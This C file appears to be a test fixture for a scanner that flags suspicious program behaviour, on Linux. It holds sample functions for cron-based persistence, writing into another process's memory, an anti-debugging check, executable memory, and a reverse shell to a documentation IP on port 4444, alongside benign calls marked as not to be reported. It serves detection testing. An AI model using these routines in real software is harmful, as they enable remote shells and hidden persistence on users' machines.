// The same as `windows.c`, for Linux.
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <dirent.h>
#include <netinet/in.h>
#include <stdio.h>
#include <stdlib.h>
#include <sys/mman.h>
#include <sys/ptrace.h>
#include <sys/socket.h>
#include <sys/uio.h>
#include <unistd.h>
#define KEEP __attribute__((noinline))

KEEP void starts_with_the_system(void) { fopen("/etc/cron.d/example", "w"); }
KEEP void enters_another(int id) { process_vm_writev(id, 0, 0, 0, 0, 0); }
KEEP void looks_for_debugger(void) { if (ptrace(PTRACE_TRACEME, 0, 0, 0) < 0) exit(1); }
KEEP void *code_in_memory(void) { return mmap(0, 4096, PROT_READ | PROT_WRITE | PROT_EXEC, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0); }

KEEP int joins(void) {
    struct sockaddr_in to = {.sin_family = AF_INET, .sin_port = htons(4444), .sin_addr.s_addr = htonl(0xc0000207)};
    int s = socket(AF_INET, SOCK_STREAM, 0);
    connect(s, (struct sockaddr *)&to, sizeof to);
    return s;
}
KEEP void gives_commands(void) {
    dup2(joins(), 0);
    execl("/bin/sh", "sh", (char *)0);
}

// Ordinary uses that must not be reported.
KEEP void ordinary(void) {
    mmap(0, 4096, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    fopen("/etc/hosts", "r");
    opendir("/tmp");
}

int main(int count, char **arguments) {
    if (count == 1) return 0;
    starts_with_the_system();
    enters_another(count);
    looks_for_debugger();
    code_in_memory();
    ordinary();
    gives_commands();
}
